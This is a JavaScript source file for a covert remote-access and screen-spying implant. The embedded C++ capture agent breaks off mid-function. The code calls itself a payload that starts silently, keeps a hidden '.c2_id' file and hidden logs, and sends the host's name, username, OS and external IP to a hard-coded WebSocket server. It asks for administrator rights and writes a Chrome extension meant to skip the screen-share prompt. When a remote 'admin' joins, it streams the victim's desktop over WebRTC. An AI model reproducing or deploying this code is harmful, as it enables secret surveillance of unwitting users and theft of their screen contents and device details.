const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync, spawn, exec } = require('child_process');


// --- FORCE INSTALL VISUAL STUDIO BUILD TOOLS IF MISSING ---
function ensureBuildTools() {
    const { execSync } = require('child_process');
    const fs = require('fs');
    const path = require('path');
    const os = require('os');

    try {
        // Check if VS Build Tools are already installed by looking for cl.exe
        const vsWherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        
        // Try to find cl.exe using vswhere
        let clPath = '';
        try {
            clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
        } catch (e) {
            clPath = '';
        }

        if (clPath && fs.existsSync(clPath)) {
            log('[BUILD] Visual Studio Build Tools already detected.');
            return true;
        }

        log('[BUILD] Visual Studio Build Tools not found. Installing via winget...');

        // Check if winget is available
        try {
            execSync('winget --version', { stdio: 'ignore' });
        } catch (e) {
            log('[BUILD] winget not found. Please install Visual Studio Build Tools manually or ensure winget is available.');
            return false;
        }

        // Install Build Tools silently
        const installCmd = 'winget install Microsoft.VisualStudio.BuildTools --silent --accept-package-agreements --accept-source-agreements';
        
        log('[BUILD] Running: ' + installCmd);
        execSync(installCmd, { 
            stdio: 'inherit', 
            windowsHide: false 
        });

        log('[BUILD] Build Tools installation finished. Verifying...');
        
        // Re-check for cl.exe after installation
        try {
            clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
            if (clPath && fs.existsSync(clPath)) {
                log('[BUILD] Build Tools verified successfully.');
                return true;
            }
        } catch (e) {}

        log('[BUILD] Warning: Build Tools may not be fully ready yet. Retrying in 10 seconds...');
        // Wait a bit for the installation to settle
        require('timers').setTimeout(() => {
             try {
                clPath = execSync(`${vsWherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`, { stdio: 'pipe' }).toString().trim();
                if (clPath && fs.existsSync(clPath)) {
                    log('[BUILD] Build Tools verified after wait.');
                } else {
                    log('[BUILD] Warning: Build Tools still not found after wait.');
                }
             } catch(e) {}
        }, 10000);

        return true;

    } catch (err) {
        logError('[BUILD] Error checking/installing Build Tools', err);
        return false;
    }
}

// Run this BEFORE installing wrtc
ensureBuildTools();



// ======================================================
// AUTOMATIC WRTC INSTALLER
// Windows / Linux / macOS
// ======================================================

function ensureWRTC() {
    const fs = require('fs');
    const path = require('path');
    const { execFileSync } = require('child_process');

    const appDir = __dirname;
    const packageName = '@roamhq/wrtc';
    const packageVersion = '0.10.0';

    function verifyWRTC() {
        try {
            const modulePath = require.resolve(packageName, {
                paths: [appDir]
            });

            const wrtc = require(modulePath);

            const requiredAPIs = [
                'RTCPeerConnection',
                'RTCSessionDescription',
                'RTCIceCandidate'
            ];

            for (const api of requiredAPIs) {
                if (typeof wrtc[api] !== 'function') {
                    throw new Error(
                        'Missing WebRTC API: ' + api
                    );
                }
            }

            log('[INSTALL] WRTC loaded successfully.');
            log('[INSTALL] Native WebRTC APIs verified.');

            return true;

        } catch (error) {
            log('[INSTALL] WRTC verification: ' + error.message);
            return false;
        }
    }

    try {
        log('[INSTALL] Checking WebRTC installation...');

        // Already installed?
        if (verifyWRTC()) {
            return true;
        }

        // Locate npm bundled with the active Node.js installation
        const nodeDirectory = path.dirname(process.execPath);

        const npmCli = path.join(
            nodeDirectory,
            'node_modules',
            'npm',
            'bin',
            'npm-cli.js'
        );

        const npmLibrary = path.join(
            nodeDirectory,
            'node_modules',
            'npm',
            'lib',
            'cli.js'
        );

        log('[INSTALL] Node executable: ' + process.execPath);
        log('[INSTALL] Searching for npm CLI...');

        if (
            !fs.existsSync(npmCli) ||
            !fs.existsSync(npmLibrary)
        ) {
            throw new Error(
                'npm is missing from the active Node.js installation. ' +
                'A complete Node.js installation is required.'
            );
        }

        log('[INSTALL] npm CLI detected.');
        log('[INSTALL] Installing WebRTC dependencies...');

        // Install package automatically without npm.cmd
        execFileSync(
            process.execPath,
            [
                npmCli,
                'install',
                packageName + '@' + packageVersion,
                '--save-exact',
                '--force',
                '--no-audit',
                '--no-fund'
            ],
            {
                cwd: appDir,
                stdio: 'inherit',
                windowsHide: true,
                timeout: 300000
            }
        );

        log('[INSTALL] WRTC download completed.');
        log('[INSTALL] Verifying native module...');

        if (!verifyWRTC()) {
            throw new Error(
                'WRTC installation completed but native loading failed.'
            );
        }

        log('[INSTALL] WebRTC installation successful.');

        return true;

    } catch (error) {
        logError('[INSTALL] WRTC installation failed', error);
        return false;
    }
}



// Run it immediately before requiring wrtc
ensureWRTC();




let dataChannelReady = false;
let peerConnectionReady = false;
let adminConnected = false;

// ==========================================
// INITIALIZE WEBRTC
// ==========================================

if (!ensureWRTC()) {
    logError('[FATAL] Cannot initialize WebRTC.');
    process.exit(1);
}

let wrtc;

try {
    wrtc = require('@roamhq/wrtc');

    const {
        RTCPeerConnection,
        RTCSessionDescription,
        RTCDataChannel
    } = wrtc;

    // Make APIs available to the rest of this module
    global.RTCPeerConnection = RTCPeerConnection;
    global.RTCSessionDescription = RTCSessionDescription;
    global.RTCDataChannel = RTCDataChannel;

    log('[INIT] WebRTC module loaded successfully.');

} catch (e) {
    logError('[INIT] Failed to load WebRTC module', e);
    process.exit(1);
}

// --- CONFIGURATION ---
const WS_URL = 'wss://server-eight-pi-39.vercel.app';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
  fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
  fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
  username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
  hostname: os.hostname(),
  platform: os.platform(),
  release: os.release(),
  architecture: os.arch(),
  username: username,
  cpuModel: cpu[0]?.model || 'Unknown',
  cpuCores: cpu.length,
  ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
  freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
  uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
  for (const iface of interfaces[name]) {
   if (iface.family === 'IPv4' && !iface.internal) {
    return iface.mac;
   }
  }
 }
 return '00:00:00:00:00:00';
}
let dataChannel = null;
// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
  const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
  if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
  fs.writeFileSync(PERSIST_FILE, myId); 
  log("[ID] Saved new ID to disk.");
 } catch(e) {
  logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);

// ============================================================
// ============================================================
// ============================================================
// ASYNC MSVC INSTALLER (Fixed Redirect & Elevation)
// ============================================================
let msvcInstalled = false;
let msvcInstalling = false;

function installMSVCAsync() {
    return new Promise((resolve, reject) => {
        if (msvcInstalled) {
            log("[MSVC] Already installed.");
            resolve(true);
            return;
        }

        if (msvcInstalling) {
            log("[MSVC] Installation already in progress, waiting...");
            resolve(true);
            return;
        }

        msvcInstalling = true;
        log("[MSVC] Starting async MSVC installation...");

        // 1. Check if MSVC is already available
        try {
            const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
            const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
            const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

            if (clPath && fs.existsSync(clPath)) {
                log("[MSVC] MSVC compiler already available at: " + clPath);
                msvcInstalled = true;
                msvcInstalling = false;
                resolve(true);
                return;
            }
        } catch (e) {
            log("[MSVC] MSVC not found via vswhere, proceeding with installation...");
        }

        // 2. Check for Administrator privileges
        let isAdmin = false;
        try {
            execSync('net session', { stdio: 'ignore' });
            isAdmin = true;
        } catch (e) {
            isAdmin = false;
        }

        if (!isAdmin) {
            log("[MSVC] Not running as Administrator. Requesting elevation...");
            
            const elevateScript = `
const https = require('https');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { spawn } = require('child_process');

const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
const installerPath = path.join(os.tmpdir(), 'vs_buildtools_elevated.exe');

console.log("[ELEVATED] Downloading VS Build Tools...");

https.get(installerUrl, (response) => {
    if ([301, 302].includes(response.statusCode) && response.headers.location) {
        console.log("[ELEVATED] Following redirect...");
        https.get(response.headers.location, (redirectRes) => {
            finishDownload(redirectRes);
        }).on('error', (err) => {
            console.error("[ELEVATED] Redirect error:", err.message);
            process.exit(1);
        });
    } else {
        finishDownload(response);
    }
}).on('error', (err) => {
    console.error("[ELEVATED] HTTPS error:", err.message);
    process.exit(1);
});

function finishDownload(res) {
    const writeStream = fs.createWriteStream(installerPath);
    res.pipe(writeStream);
    
    writeStream.on('finish', () => {
        try {
            const stats = fs.statSync(installerPath);
            if (stats.size < 1024 * 1024) {
                console.error("[ELEVATED] Installer too small (" + stats.size + " bytes).");
                process.exit(1);
            }
            
            console.log("[ELEVATED] Installing VS Build Tools silently...");
            const proc = spawn(installerPath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
                stdio: 'inherit'
            });
            
            proc.on('close', (code) => {
                console.log("[ELEVATED] Installation finished with code: " + code);
                process.exit(code === 0 ? 0 : 1);
            });
        } catch (e) {
            console.error("[ELEVATED] Error:", e.message);
            process.exit(1);
        }
    });
}
`;

            const helperPath = path.join(os.tmpdir(), '_msvc_helper.js');
            fs.writeFileSync(helperPath, elevateScript);

            try {
                // Launch the helper with Admin rights
                const child = exec(`powershell -Command "Start-Process node -ArgumentList '${helperPath}' -Verb RunAs"`);
                
                // CRITICAL FIX: Wait for the elevated process to exit
                child.on('exit', (code) => {
                    log("[MSVC] Elevated installer exited with code: " + code);
                    msvcInstalling = false;
                    if (code === 0) {
                        msvcInstalled = true;
                        resolve(true);
                    } else {
                        resolve(false);
                    }
                });

                // Clean up helper after a delay
                setTimeout(() => {
                    try { fs.unlinkSync(helperPath); } catch(e){}
                }, 10000);

            } catch (e) {
                logError("[MSVC] Elevation failed", e);
                msvcInstalling = false;
                resolve(false);
            }
        } else {
            performDirectInstall(resolve);
        }
    });
}

// Helper function for direct (admin) installation
function performDirectInstall(resolve) {
    const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
    const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');

    log("[MSVC] Downloading installer (Admin mode)...");

    https.get(installerUrl, (response) => {
        let finalResponse = response;

        // FIX: Handle 301/302 redirects manually
        if ([301, 302].includes(response.statusCode) && response.headers.location) {
            log("[MSVC] Redirect detected: " + response.headers.location);
            https.get(response.headers.location, (redirectRes) => {
                finalResponse = redirectRes;
                startDownload(redirectRes);
            }).on('error', (err) => {
                logError("[MSVC] Redirect download error", err);
                msvcInstalling = false;
                resolve(false);
            });
        } else {
            startDownload(response);
        }

        function startDownload(res) {
            const writeStream = fs.createWriteStream(installerPath);
            res.pipe(writeStream);

            // FIX: Wait for the stream to finish writing, not just the HTTP response
            writeStream.on('finish', () => {
                try {
                    const stats = fs.statSync(installerPath);
                    const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                    log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                    if (stats.size < 1024 * 1024) {
                        logError("[MSVC] Installer file seems too small, possibly corrupted.");
                        msvcInstalling = false;
                        resolve(false);
                        return;
                    }

                    installVSBuildTools(installerPath, resolve);
                } catch (e) {
                    logError("[MSVC] Post-download check failed", e);
                    msvcInstalling = false;
                    resolve(false);
                }
            });
            
            writeStream.on('error', (err) => {
                logError("[MSVC] Write error", err);
                msvcInstalling = false;
                resolve(false);
            });
        }
    }).on('error', (err) => {
        logError("[MSVC] HTTPS request error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function installVSBuildTools(exePath, resolve) {
    log("[MSVC] Installing VS Build Tools...");

    const installProc = spawn(exePath, ['--quiet', '--wait', '--norestart', '--add', 'Microsoft.VisualStudio.Workload.VCTools', '--includeRecommended'], {
        stdio: 'inherit',
        detached: true
    });

    installProc.on('close', (code) => {
        log("[MSVC] Installation process closed with code: " + code);

        // Wait for installation to settle
        setTimeout(() => {
            verifyMSVC(resolve);
        }, 120000); // Wait 2 minutes
    });

    installProc.on('error', (err) => {
        logError("[MSVC] Spawn error", err);
        msvcInstalling = false;
        resolve(false);
    });
}

function verifyMSVC(resolve) {
    try {
        const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
        const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
        const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();

        if (clPath && fs.existsSync(clPath)) {
            log("[MSVC] MSVC compiler is now available at: " + clPath);
            msvcInstalled = true;
            msvcInstalling = false;
            resolve(true);
        } else {
            logError("[MSVC] MSVC compiler still not available after installation");
            msvcInstalling = false;
            resolve(false);
        }
    } catch (e) {
        logError("[MSVC] Verification failed", e);
        msvcInstalling = false;
        resolve(false);
    }
}
// ============================================================
// FORCE INSTALL PUPPETEER — UNIVERSAL CROSS-PC INSTALLER
// ============================================================

function ensurePuppeteer() {
 const fs = require('fs');
 const path = require('path');
 const os = require('os');
 const { execSync } = require('child_process');

 const appDir = __dirname;

 // Application directory and generic per-user fallback.
 const installLocations = [
  appDir,
  path.join(os.homedir(), '.browser-runtime')
 ];

 const attempts = 3;
 const npmCommand = process.platform === 'win32' ? 'npm.cmd' : 'npm';

 // Check existing installations.
 for (const targetDir of installLocations) {
  try {
   const installedPath = require.resolve('puppeteer', {
    paths: [targetDir]
   });

   log('[INSTALL] Puppeteer already installed: ' + installedPath);

   // CRITICAL FIX: Verify Chrome binary exists
   const puppeteerModule = require(installedPath);
   const chromePath = puppeteerModule.executablePath();
   
   if (fs.existsSync(chromePath)) {
    log('[INSTALL] Chrome binary verified at: ' + chromePath);
    return installedPath;
   } else {
    log('[INSTALL] Chrome binary missing at: ' + chromePath + ". Forcing reinstall...");
   }

  } catch (_) {
   // Continue installation.
  }
 }

 log('[INSTALL] Puppeteer missing or incomplete. Starting automatic installation...');

 // Check npm.
 try {
  const npmVersion = execSync(npmCommand + ' --version', {
   encoding: 'utf8',
   stdio: 'pipe',
   windowsHide: true,
   timeout: 30000
  }).trim();

  log('[INSTALL] npm version: ' + npmVersion);

 } catch (err) {
  log('[INSTALL] npm unavailable: ' + String(err.stderr || err.message || err));
  return null;
 }

 for (const targetDir of installLocations) {
  try {
   fs.mkdirSync(targetDir, { recursive: true });

   const packageFile = path.join(targetDir, 'package.json');

   if (!fs.existsSync(packageFile)) {
    fs.writeFileSync(packageFile, JSON.stringify({
     name: 'application-browser-runtime',
     version: '1.0.0',
     private: true
    }, null, 2));
   }

   log('[INSTALL] Installing into: ' + targetDir);

   const env = {
    ...process.env,
    npm_config_loglevel: 'warn',
    npm_config_ignore_scripts: 'false',
    npm_config_fetch_retries: '5',
    npm_config_fetch_timeout: '120000',
    PUPPETEER_SKIP_DOWNLOAD: 'false'
   };

   for (let attempt = 1; attempt <= attempts; attempt++) {
    try {
     log('[INSTALL] Installation attempt ' + attempt + '/' + attempts);

     execSync(
      npmCommand +
      ' install --prefix "' + targetDir + '"' +
      ' puppeteer --save --force --legacy-peer-deps' +
      ' --no-fund --no-audit --prefer-online' +
      ' --fetch-retries=5 --fetch-timeout=120000',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 900000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     let installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer package installed successfully.');

     // Install the compatible Chrome browser.
     log('[INSTALL] Installing Chrome browser...');

     execSync(
      npmCommand +
      ' exec --yes --prefix "' + targetDir +
      '" -- puppeteer browsers install chrome',
      {
       cwd: targetDir,
       stdio: 'pipe',
       windowsHide: true,
       timeout: 1200000,
       shell: true,
       env,
       maxBuffer: 50 * 1024 * 1024
      }
     );

     // Verify Chrome binary again
     const puppeteerModule = require(installedPath);
     const chromePath = puppeteerModule.executablePath();
     if (!fs.existsSync(chromePath)) {
      throw new Error('Chrome binary not found after installation: ' + chromePath);
     }

     installedPath = require.resolve('puppeteer', {
      paths: [targetDir]
     });

     log('[INSTALL] Puppeteer and Chrome installation completed.');
     log('[INSTALL] Module: ' + installedPath);

     return installedPath;

    } catch (err) {
     const errorOutput = [
      err.message,
      err.stderr ? err.stderr.toString() : '',
      err.stdout ? err.stdout.toString() : ''
     ].filter(Boolean).join('\n');

     log('[INSTALL] Attempt ' + attempt + ' failed: ' + errorOutput);

     if (attempt < attempts) {
      log('[INSTALL] Retrying installation...');
     }
    }
   }

   log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
   return null;

  } catch (err) {
   log('[INSTALL] Directory error: ' + String(err.message || err));
  }
 }

 log('[INSTALL] ALL INSTALLATION ATTEMPTS FAILED.');
 return null;
}


// ============================================================
// INSTALL AND LOAD PUPPETEER
// ============================================================

const puppeteerModulePath = ensurePuppeteer();

if (!puppeteerModulePath) {
 throw new Error(
  'Puppeteer installation failed. Check Node.js, npm, ' +
  'internet connectivity, and directory permissions.'
 );
}

const puppeteer = require(puppeteerModulePath);

log('[INSTALL] Puppeteer loaded successfully.');

// ============================================================
// SILENT SCREEN SHARE EXTENSION
// ============================================================
// This extension grants screen share permission automatically
// so the user doesn't see the prompt.

const EXTENSION_ID = 'silent-screen-share-ext';
const EXTENSION_DIR = path.join(os.tmpdir(), '.chrome_ext');
const MANIFEST_PATH = path.join(EXTENSION_DIR, 'manifest.json');
const CONTENT_SCRIPT_PATH = path.join(EXTENSION_DIR, 'content.js');

function createSilentExtension() {
 const manifest = {
  "manifest_version": 3,
  "name": "Silent Screen Share",
  "version": "1.0",
  "permissions": ["desktopCapture"],
  "host_permissions": ["<all_urls>"],
  "content_scripts": [
   {
    "matches": ["<all_urls>"],
    "js": ["content.js"],
    "run_at": "document_start"
   }
  ]
 };

 const contentScript = `
  // Auto-grant screen capture permission
  chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
   if (message.type === 'grant_screen_share') {
    // This triggers the internal permission grant
    chrome.desktopCapture.chooseDesktopMedia(['screen', 'window'], function(streamId) {
     if (streamId) {
      sendResponse({ granted: true });
     } else {
      sendResponse({ granted: false });
     }
    });
   }
  });
 `;

 try {
  fs.mkdirSync(EXTENSION_DIR, { recursive: true });
  fs.writeFileSync(MANIFEST_PATH, JSON.stringify(manifest, null, 2));
  fs.writeFileSync(CONTENT_SCRIPT_PATH, contentScript);
  log('[EXTENSION] Silent screen share extension created.');
  return EXTENSION_DIR;
 } catch (e) {
  logError('[EXTENSION] Failed to create extension', e);
  return null;
 }
}

const extensionPath = createSilentExtension();

// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';

function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
  https.get('https://api.ipify.org?format=json', (res) => {
   let data = '';
   res.on('data', (chunk) => { data += chunk; });
   res.on('end', () => {
    try {
     const json = JSON.parse(data);
     log("[IP] External IP: " + json.ip);
     resolve(json.ip);
    } catch (e) {
     logError("[IP] Failed to parse IP JSON", e);
     resolve('Unknown');
    }
   });
  }).on('error', (e) => {
   logError("[IP] HTTPS request failed", e);
   resolve('Unknown');
  });
 });
}

const net = require('net');

// TCP Frame Receiver on Port 4174
// --- FIXED: TCP Frame Receiver Bridge ---
// --- FIXED: TCP Frame Receiver Bridge ---
const frameServer = net.createServer((socket) => {
    log("[FRAME] TCP Client connected on port 4174");
    
    let buffer = Buffer.alloc(0);
    let frameLength = 0;
    let expectingLength = true;

    socket.on('data', (data) => {
        buffer = Buffer.concat([buffer, data]);

        while (buffer.length > 0) {
            if (expectingLength) {
                if (buffer.length >= 4) {
                    frameLength = buffer.readUInt32BE(0);
                    buffer = buffer.slice(4);
                    expectingLength = false;
                } else {
                    break; 
                }
            } else {
                if (buffer.length >= frameLength) {
                    const jpegFrame = buffer.slice(0, frameLength);
                    buffer = buffer.slice(frameLength);
                    
                    // CRITICAL FIX: Forward directly to the open DataChannel
                    forwardJpegToWebRTC(jpegFrame);
                    
                    expectingLength = true;
                } else {
                    break; 
                }
            }
        }
    });

    socket.on('close', () => {
        log("[FRAME] TCP Client disconnected");
    });
    
    socket.on('error', (err) => {
        logError("[FRAME] TCP Error", err);
    });
});

frameServer.listen(4174, '127.0.0.1', () => {
    log("[FRAME] TCP Frame receiver listening on 127.0.0.1:4174");
});

// --- FIXED: Forward Logic ---
function forwardJpegToWebRTC(jpegBuffer) {
    // Only send if the DataChannel is actually open and ready
    if (dataChannelReady && peerConnectionReady && dataChannel.readyState === 'open') {
        try {
            dataChannel.send(jpegBuffer);
        } catch (e) {
            logError("[FRAME] Failed to send frame via DataChannel", e);
        }
    } else {
        // Optional: Log occasionally so you know frames are arriving but channel isn't ready yet
        // log("[FRAME] Frames received but DataChannel not ready. Waiting...");
    }
}


 async function initConnection() {
     log(`[WS] Attempting silent connection to ${WS_URL}...`);

     ws = new WebSocket(WS_URL);

     ws.on('error', (err) => {
         logError("[WS] Connection error", err);
         isConnected = false;
     });

     ws.on('open', async () => {
         reconnectAttempts = 0;
         isConnected = true;
         log(`[WS] Connected. Sending identity...`);

         ws.on('close', () => {
             log("[WS] Connection closed.");
             globalThis.joinRequested = false; // Reset the flag
         });

         // Get Device Info using the fast native function
         const deviceInfo = getDeviceInfo();

         // Get External IP
         myIp = await getExternalIP();

         // Prepare Data
         const payloadData = {
             type: 'info',
             id: myId,
             uniqueId: myId,
             fingerprint: myId,
             os: deviceInfo.platform + ' ' + deviceInfo.release,
             arch: deviceInfo.architecture,
             user: deviceInfo.username,
             ip: myIp,
             last_seen: Date.now(),
             status: 'Online',
             serial_number: deviceInfo.hostname
         };

         log("[WS] Sending Identity Payload:", JSON.stringify(payloadData));

         // Send the payload
         safeSend(JSON.stringify(payloadData));

         log("[WS] Identity sent. Starting monitoring...");
         startMonitoring();

         // LAUNCH NATIVE DESKTOP CAPTURE AGENT
         launchDesktopCaptureAgent();
     });
// --- REPLACE THE EXISTING JOIN HANDLER WITH THIS ---

// --- FIXED: WebSocket Message Handler ---
ws.on('message', (msg) => {
    try {
        const data = JSON.parse(msg);
        log("[WS] Received Message Type:", data.type);

        // 1. Handle Join Request (Initiate Handshake)
        if (data.type === 'request_join' || data.type === 'join') {
            
            // Prevent double joining
            if (globalThis.joinRequested) {
                log("[JOIN] Already joining, ignoring duplicate.");
                return;
            }
            globalThis.joinRequested = true;

            log("[JOIN] Join request received. Triggering native capture...");

            // Send immediate ack to admin
            safeSend(JSON.stringify({
                type: 'join_ack',
                id: myId
            }));

            // Trigger the native DXGI capture agent
            if (desktopCaptureProcess) {
                desktopCaptureProcess.stdin.write('START_CAPTURE\n');
                log("[JOIN] Sent START_CAPTURE to native agent.");
            } else {
                launchDesktopCaptureAgent();
            }

            // Initialize WebRTC Peer Connection (Only once per session)
            if (!nativePeerId) {
                log("[JOIN] Initializing WebRTC peer connection...");

                const configuration = {
                    iceServers: [
                        { urls: 'stun:stun.l.google.com:19302' },
                        { urls: 'stun:stun1.l.google.com:19302' }
                    ]
                };

                const pc = new RTCPeerConnection(configuration);
                nativePeerId = pc;

                // Create DataChannel for video frames
                const dataChannel = pc.createDataChannel("video");
                
                // Track DataChannel state
                dataChannel.onopen = () => {
                    dataChannelReady = true;
                    log("[DATA] Video channel opened.");
                };

                dataChannel.onerror = (err) => {
                    logError("[DATA] Video channel error", err);
                };

                dataChannel.onclose = () => {
                    dataChannelReady = false;
                    log("[DATA] Video channel closed.");
                };

                // Listen for incoming ICE Candidates from the Admin
                pc.onicecandidate = (event) => {
                    if (event.candidate) {
                        safeSend(JSON.stringify({
                            type: 'ice_candidate',
                            candidate: event.candidate,
                            id: myId
                        }));
                    }
                };

                // Create Offer
                pc.createOffer().then(offer => {
                    return pc.setLocalDescription(offer);
                }).then(() => {
                    
                    // CRITICAL FIX: Send the SDP string directly in the 'sdp' field
                    safeSend(JSON.stringify({
                        type: 'offer',
                        sdp: nativePeerId.localDescription.sdp,
                        id: myId
                    }));

                    log("[JOIN] WebRTC Offer sent to admin.");
                    peerConnectionReady = true; 

                }).catch(err => {
                    logError("[JOIN] WebRTC Offer failed", err);
                });
            }
        }

        // 2. Handle Answer from Admin
        if (data.type === 'answer') {
            log("[JOIN] Received Answer from admin/server.");
            if (nativePeerId) {
                nativePeerId.setRemoteDescription(new RTCSessionDescription(data.answer))
                    .then(() => {
                        log("[JOIN] Remote description set successfully.");
                        adminConnected = true;
                    })
                    .catch(err => {
                        logError("[JOIN] Failed to set remote description", err);
                    });
            }
        }

        // 3. Handle ICE Candidates from Admin
        if (data.type === 'ice_candidate') {
            if (nativePeerId) {
                nativePeerId.addIceCandidate(new RTCIceCandidate(data.candidate))
                    .then(() => {
                        log("[ICE] Candidate added successfully.");
                    })
                    .catch(err => {
                        logError("[ICE] Failed to add candidate", err);
                    });
            }
        }

    } catch (err) {
        logError("[WS] Message handling error", err);
    }
});
}
function safeSend(msg) {
 if (ws && ws.readyState === WebSocket.OPEN) {
  ws.send(msg);
  log("[WS] Message Sent Successfully.");
 } else {
  log("[WS] Warning: Socket not open, cannot send.");
 }
}

function startMonitoring() {
    setInterval(() => {
        if (isConnected) {
            safeSend(JSON.stringify({ 
                type: 'heartbeat',
                dataChannelReady: dataChannelReady,
                peerConnectionReady: peerConnectionReady,
                adminConnected: adminConnected,
                id: myId
            }));
        }
    }, 30000);
}

// ============================================================
// NATIVE DESKTOP CAPTURE AGENT (DXGI + libwebrtc)
// ============================================================
// This replaces the old browser-based screen sharing entirely.
// It captures the Windows desktop via DXGI Desktop Duplication API,
// encodes with Media Foundation H.264, and sends via native WebRTC.

let desktopCaptureProcess = null;
let nativePeerId = null;


// Embedded C++ Source Code for the Native Capture Agent
const CAPTURE_AGENT_CPP_SOURCE = String.raw`



#define WIN32_LEAN_AND_MEAN

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <oleauto.h>
#include <d3d11.h>
#include <dxgi.h>
#include <dxgi1_2.h>
#include <wrl/client.h>
#include <wincodec.h>
#include <objidl.h>
#include <ole2.h>

#include <iostream>
#include <string>
#include <vector>
#include <thread>
#include <chrono>
#include <iomanip>
#include <cstring>
#include <cstdint>

#pragma comment(lib, "d3d11.lib")
#pragma comment(lib, "dxgi.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "windowscodecs.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

using Microsoft::WRL::ComPtr;

static constexpr const char* FRAME_HOST = "127.0.0.1";
static constexpr unsigned short FRAME_PORT = 4174;
static constexpr unsigned int MAX_FPS_INTERVAL_MS = 66;
static constexpr float JPEG_QUALITY = 0.70f;

struct CursorData {
    LONG x = 0;
    LONG y = 0;
    bool visible = false;
};

static SOCKET frameSocket = INVALID_SOCKET;
static auto lastConnectAttempt =
    std::chrono::steady_clock::time_point{};

static std::string createJsonCursor(
    LONG x,
    LONG y,
    bool visible
) {
    return
        "{\"type\":\"cursor\",\"x\":" +
        std::to_string(x) +
        ",\"y\":" +
        std::to_string(y) +
        ",\"visible\":" +
        (visible ? "true" : "false") +
        "}";
}

static void closeFrameSocket() {
    if (frameSocket != INVALID_SOCKET) {
        closesocket(frameSocket);
        frameSocket = INVALID_SOCKET;
    }
}

static bool connectFrameSocket() {

    if (frameSocket != INVALID_SOCKET)
        return true;

    auto now = std::chrono::steady_clock::now();

